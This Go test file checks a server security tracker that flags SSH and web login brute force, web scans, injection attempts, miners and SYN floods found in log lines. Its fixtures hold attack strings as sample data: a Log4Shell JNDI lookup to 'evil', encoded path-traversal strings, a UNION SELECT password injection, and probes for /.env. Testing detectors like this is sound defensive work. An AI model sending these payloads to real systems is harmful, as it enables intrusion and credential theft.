//go:build testing

package security

import (
	"fmt"
	"net/netip"
	"testing"
	"time"

	entity "github.com/henrygd/beszel/internal/entities/security"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

var start = time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)

func newTestTracker() *Tracker {
	t := NewTracker()
	t.Advance(start)
	return t
}

func repeat(n int, fn func()) {
	for range n {
		fn()
	}
}

func TestHostLineRules(t *testing.T) {
	tests := []struct {
		name  string
		lines []string
		times int
		want  entity.Rule // empty if nothing should be found
		ip    string
	}{
		{"failed passwords", []string{"Failed password for root from 203.0.113.5 port 4022 ssh2"}, 10, entity.RuleSSHBruteForce, "203.0.113.5"},
		{"below threshold", []string{"Failed password for root from 203.0.113.5 port 4022 ssh2"}, 9, "", ""},
		{"key-only server", []string{"Connection closed by authenticating user root 2001:db8::1 port 4022 [preauth]"}, 10, entity.RuleSSHBruteForce, "2001:db8::1"},
		{"address in user name is ignored", []string{"Failed password for invalid user x from 192.0.2.1 port 1 from 203.0.113.5 port 4022 ssh2"}, 10, entity.RuleSSHBruteForce, "203.0.113.5"},
		{"dropbear", []string{"Bad password attempt for 'root' from 203.0.113.5:4022"}, 10, entity.RuleSSHBruteForce, "203.0.113.5"},
		{"sudo", []string{"pam_unix(sudo:auth): authentication failure; logname=bob uid=1000 euid=0 tty=/dev/pts/0 ruser=bob rhost=  user=bob"}, 5, entity.RuleSudoFailures, ""},
		{"normal logins", []string{"Accepted publickey for bob from 203.0.113.5 port 4022 ssh2: ED25519 SHA256:abc", "Accepted password for bob from 203.0.113.5 port 4022 ssh2"}, 50, "", ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tracker := newTestTracker()
			repeat(tt.times, func() {
				for _, line := range tt.lines {
					tracker.HostLine([]byte(line))
				}
			})
			assertFinding(t, tracker, tt.want, "", tt.ip)
		})
	}
}

func assertFinding(t *testing.T, tracker *Tracker, rule entity.Rule, source, ip string) {
	t.Helper()
	findings := tracker.Report(start).Findings
	if rule == "" {
		assert.Empty(t, findings)
		return
	}
	require.Len(t, findings, 1)
	assert.Equal(t, rule, findings[0].Rule)
	assert.Equal(t, source, findings[0].Source)
	if ip != "" {
		assert.Equal(t, []string{ip}, findings[0].IPs)
	} else {
		assert.Empty(t, findings[0].IPs)
	}
}

func TestLoginAfterFailures(t *testing.T) {
	fail := []byte("Failed password for root from 203.0.113.5 port 4022 ssh2")
	login := []byte("Accepted password for root from 203.0.113.5 port 4023 ssh2")

	tracker := newTestTracker()
	repeat(sshFailuresBeforeLogin-1, func() { tracker.HostLine(fail) })
	tracker.HostLine(login)
	assert.Empty(t, tracker.Report(start).Findings, "a few typos before logging in are normal")

	tracker.HostLine(fail)
	tracker.HostLine([]byte("Accepted password for bob from 203.0.113.5 port 4023 ssh2"))
	assert.Empty(t, tracker.Report(start).Findings, "a different account on the same address is unrelated")
	tracker.HostLine([]byte("Accepted password for bob from 198.51.100.1 port 4023 ssh2"))
	assert.Empty(t, tracker.Report(start).Findings, "a login from another address is unrelated")

	tracker.HostLine(login)
	findings := tracker.Report(start).Findings
	require.Len(t, findings, 1)
	assert.Equal(t, entity.RuleSSHLoginAfterFailures, findings[0].Rule)
	assert.True(t, findings[0].Critical)
	assert.Equal(t, []string{"203.0.113.5"}, findings[0].IPs)
}

func TestDropbearLoginAfterFailuresUsesSameAccount(t *testing.T) {
	tracker := newTestTracker()
	repeat(5, func() { tracker.HostLine([]byte("Bad password attempt for 'root' from 203.0.113.5:4022")) })
	tracker.HostLine([]byte("Password auth succeeded for 'bob' from 203.0.113.5:4023"))
	assert.Empty(t, tracker.Report(start).Findings)
	tracker.HostLine([]byte("Password auth succeeded for 'root' from 203.0.113.5:4023"))
	assertFinding(t, tracker, entity.RuleSSHLoginAfterFailures, "", "203.0.113.5")
}

func TestContainerLineRules(t *testing.T) {
	const ip = "203.0.113.5"
	clf := func(method, target string, status int) string {
		return fmt.Sprintf(`%s - - [01/Jan/2026:00:00:00 +0000] "%s %s HTTP/1.1" %d 153 "-" "curl/8"`, ip, method, target, status)
	}
	caddy := `{"level":"info","logger":"http.log.access","request":{"remote_ip":"172.18.0.1","client_ip":"203.0.113.5","proto":"HTTP/2.0","method":"GET","host":"example.com","uri":"/.env"},"status":404}`
	traefik := `{"ClientAddr":"203.0.113.5:5000","ClientHost":"203.0.113.5","DownstreamStatus":401,"RequestMethod":"POST","RequestPath":"/api/login"}`

	tests := []struct {
		name  string
		line  string
		times int
		want  entity.Rule
		ip    string
	}{
		{"scan", clf("GET", "/.env", 404), 10, entity.RuleWebScan, ip},
		{"scan with virtual host first", "example.com:443 " + clf("GET", "/.git/config", 404), 10, entity.RuleWebScan, ip},
		{"scan in Caddy JSON", caddy, 10, entity.RuleWebScan, ip},
		{"traversal", clf("GET", "/a?f=../../x", 400), 3, entity.RuleWebInjection, ip},
		{"encoded traversal", clf("GET", "/a?f=%2e%2E%2fx/%2e%2e%2f%2e%2e%2f", 400), 3, entity.RuleWebInjection, ip},
		{"double encoded traversal", clf("GET", "/a?f=%252e%252e%252f%252e%252e%252f", 400), 3, entity.RuleWebInjection, ip},
		{"sql injection", clf("GET", "/?id=1+UNION+SELECT+password", 200), 3, entity.RuleWebInjection, ip},
		{"log4shell in a header", ip + ` - - [x] "GET / HTTP/1.1" 200 1 "-" "${jndi:ldap://evil/a}"`, 3, entity.RuleWebInjection, ip},
		{"login brute force", clf("POST", "/api/login", 401), 15, entity.RuleWebLoginBruteForce, ip},
		{"login brute force in Traefik JSON", traefik, 15, entity.RuleWebLoginBruteForce, ip},
		{"WordPress brute force", clf("POST", "/wp-login.php", 200), 15, entity.RuleWebLoginBruteForce, ip},
		{"miner", "[2026-01-01 00:00:00] net use pool stratum+tcp://pool.example:3333", 1, entity.RuleMiner, ""},
		{"sshd in a container", "sshd[7]: Failed password for root from 203.0.113.5 port 22 ssh2", 10, entity.RuleSSHBruteForce, ip},

		{"normal requests", clf("GET", "/index.html", 200), 500, "", ""},
		{"missing pages", clf("GET", "/missing.png", 404), 500, "", ""},
		{"expired API token polling", clf("GET", "/api/items", 401), 500, "", ""},
		{"successful logins", clf("POST", "/login", 302), 500, "", ""},
		{"viewing the WordPress login page", clf("GET", "/wp-login.php", 200), 500, "", ""},
		{"miner URL in a request", clf("GET", "/?x=stratum+tcp://a", 200), 1, "", ""},
		{"application output", `time=x level=error msg="could not open /etc/passwd or /.env"`, 500, "", ""},
		{"malformed", `" HTTP/ "GET`, 50, "", ""},
		{"malformed JSON", `{"method":"GET","uri":"`, 50, "", ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tracker := newTestTracker()
			repeat(tt.times, func() { tracker.ContainerLine([]byte(tt.line), "web") })
			assertFinding(t, tracker, tt.want, "web", tt.ip)
		})
	}
}

// A client controls the URL and headers, but must not be able to blame another address.
func TestJSONAddressCannotBeForged(t *testing.T) {
	req, ok := parseRequest([]byte(`{"request":{"headers":{"User-Agent":["\"client_ip\":\"192.0.2.1\""]},"remote_ip":"203.0.113.5","method":"GET","uri":"/\"status\":200"},"status":404}`))
	require.True(t, ok)
	assert.Equal(t, "203.0.113.5", req.ip.String())
	assert.Equal(t, 404, req.status)
}

func TestDistributedAttack(t *testing.T) {
	tracker := newTestTracker()
	for i := range 50 {
		tracker.HostLine(fmt.Appendf(nil, "Failed password for root from 203.0.113.%d port 1 ssh2", i))
	}
	findings := tracker.Report(start).Findings
	require.Len(t, findings, 1)
	assert.EqualValues(t, 50, findings[0].Count)
	assert.Len(t, findings[0].IPs, maxReportedIPs)
}

func TestTopIPsOrderAndLimit(t *testing.T) {
	g := &group{ips: map[netip.Addr]counter{
		netip.MustParseAddr("203.0.113.4"): {cur: 1},
		netip.MustParseAddr("203.0.113.3"): {cur: 5},
		netip.MustParseAddr("203.0.113.2"): {cur: 5},
		netip.MustParseAddr("203.0.113.1"): {cur: 2},
	}}
	assert.Equal(t, []string{"203.0.113.2", "203.0.113.3", "203.0.113.1"}, g.topIPs())
}

func TestWindowAndHold(t *testing.T) {
	line := []byte("Failed password for root from 203.0.113.5 port 1 ssh2")

	// Slow attempts that never add up within the window
	tracker := newTestTracker()
	for i := range 20 {
		now := start.Add(time.Duration(i) * bucketDuration)
		tracker.Advance(now)
		repeat(4, func() { tracker.HostLine(line) })
		assert.Empty(t, tracker.Report(now).Findings)
	}

	// A finding is held after the attack stops, then dropped together with its state
	tracker = newTestTracker()
	repeat(10, func() { tracker.HostLine(line) })
	require.Len(t, tracker.Report(start).Findings, 1)
	for now := start; now.Before(start.Add(2 * time.Hour)); now = now.Add(time.Minute) {
		tracker.Advance(now)
		if now.Sub(start) == 20*time.Minute {
			assert.Len(t, tracker.Report(now).Findings, 1)
		}
		tracker.Report(now)
	}
	assert.Empty(t, tracker.Report(start.Add(2*time.Hour)).Findings)
	assert.Empty(t, tracker.groups)
}

func TestSynFloodNeedsTwoScans(t *testing.T) {
	tracker := newTestTracker()
	tracker.SynFlood(true)
	assert.Empty(t, tracker.Report(start).Findings)
	tracker.SynFlood(false)
	tracker.SynFlood(true)
	assert.Empty(t, tracker.Report(start).Findings, "separated spikes must not trigger")
	tracker.SynFlood(true)
	assert.Len(t, tracker.Report(start).Findings, 1)
}

func TestCriticalLoginsIncludeEveryAddress(t *testing.T) {
	tracker := newTestTracker()
	for i := 1; i <= 4; i++ {
		ip := netip.AddrFrom4([4]byte{203, 0, 113, byte(i)})
		tracker.Add(entity.RuleSSHLoginAfterFailures, entity.HostSource, ip)
	}
	findings := tracker.Report(start).Findings
	require.Len(t, findings, 4)
	for i, finding := range findings {
		assert.Equal(t, []string{fmt.Sprintf("203.0.113.%d", i+1)}, finding.IPs)
		assert.EqualValues(t, 1, finding.Count)
	}
	tracker.Advance(start.Add(Window))
	tracker.Add(entity.RuleSSHLoginAfterFailures, entity.HostSource, netip.MustParseAddr("203.0.113.5"))
	assert.Len(t, tracker.Report(start.Add(Window)).Findings, 5, "earlier addresses retain their own hold time")
}

func TestCriticalGroupsAreBounded(t *testing.T) {
	tracker := newTestTracker()
	for i := range maxCriticalGroups + 50 {
		tracker.Add(entity.RuleMiner, fmt.Sprint(i), netip.Addr{})
	}
	assert.Len(t, tracker.groups, maxCriticalGroups)
	assert.True(t, tracker.Report(start).Incomplete)
	tracker.Advance(start.Add(time.Hour))
	tracker.Add(entity.RuleMiner, "another", netip.Addr{})
	require.Len(t, tracker.Report(start.Add(time.Hour)).Findings, 1)
	assert.Equal(t, 1, tracker.criticalGroups)
}

func TestStateIsBounded(t *testing.T) {
	tracker := newTestTracker()
	for i := range 5000 {
		ip := netip.AddrFrom4([4]byte{10, 0, byte(i >> 8), byte(i)})
		tracker.Add(entity.RuleSSHBruteForce, "", ip)
		tracker.Add(entity.RuleWebScan, fmt.Sprint(i), ip)
	}
	assert.Len(t, tracker.groups, maxGroups)
	assert.Len(t, tracker.groups[groupKey{rule: entity.RuleSSHBruteForce}].ips, maxIPsPerGroup)

	tracker.Add(entity.RuleMiner, "web", netip.Addr{})
	assert.Equal(t, entity.RuleMiner, tracker.Report(start).Findings[0].Rule, "noise must not hide critical findings")
}

func FuzzContainerLine(f *testing.F) {
	f.Add([]byte(`1.2.3.4 - - [x] "GET /%2e%2e%2f HTTP/1.1" 200 1`))
	f.Add([]byte(`{"client_ip":"1.2.3.4","method":"GET","uri":"/\"","status":4`))
	f.Add([]byte(`Failed password for x from [::1]:22 port 1`))
	f.Fuzz(func(t *testing.T, line []byte) {
		tracker := newTestTracker()
		tracker.ContainerLine(line, "c")
		tracker.HostLine(line)
		tracker.Report(start)
	})
}

func BenchmarkContainerLine(b *testing.B) {
	for name, line := range map[string]string{
		"app":    `2026-01-01T00:00:00Z INFO processed job id=12345 queue=default duration=12ms worker=3 status=ok`,
		"access": `203.0.113.5 - - [01/Jan/2026:00:00:00 +0000] "GET /assets/app.3f2a.js?v=12 HTTP/1.1" 200 15312 "https://example.com/" "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"`,
		"json":   `{"level":"info","request":{"remote_ip":"172.18.0.1","client_ip":"203.0.113.5","method":"GET","host":"example.com","uri":"/assets/app.js"},"status":200}`,
	} {
		b.Run(name, func(b *testing.B) {
			tracker := newTestTracker()
			data := []byte(line)
			b.ReportAllocs()
			for b.Loop() {
				tracker.ContainerLine(data, "web")
			}
		})
	}
}

func TestLoginAfterFailuresIgnoresInvalidAccount(t *testing.T) {
	for _, line := range []string{
		"Failed password for invalid user root from 203.0.113.5 port 4022 ssh2",
		"Connection closed by invalid user root 203.0.113.5 port 4022 [preauth]",
		"Failed password for root other from 203.0.113.5 port 4022 ssh2",
	} {
		tracker := newTestTracker()
		repeat(sshFailuresBeforeLogin, func() { tracker.HostLine([]byte(line)) })
		tracker.HostLine([]byte("Accepted password for root from 203.0.113.5 port 4023 ssh2"))
		assert.Empty(t, tracker.Report(start).Findings, line)
	}
}

func TestSynFloodResetsAfterPause(t *testing.T) {
	tracker := newTestTracker()
	tracker.SynFlood(true)
	tracker.Advance(start.Add(time.Hour))
	tracker.SynFlood(true)
	assert.Empty(t, tracker.Report(start.Add(time.Hour)).Findings)
}
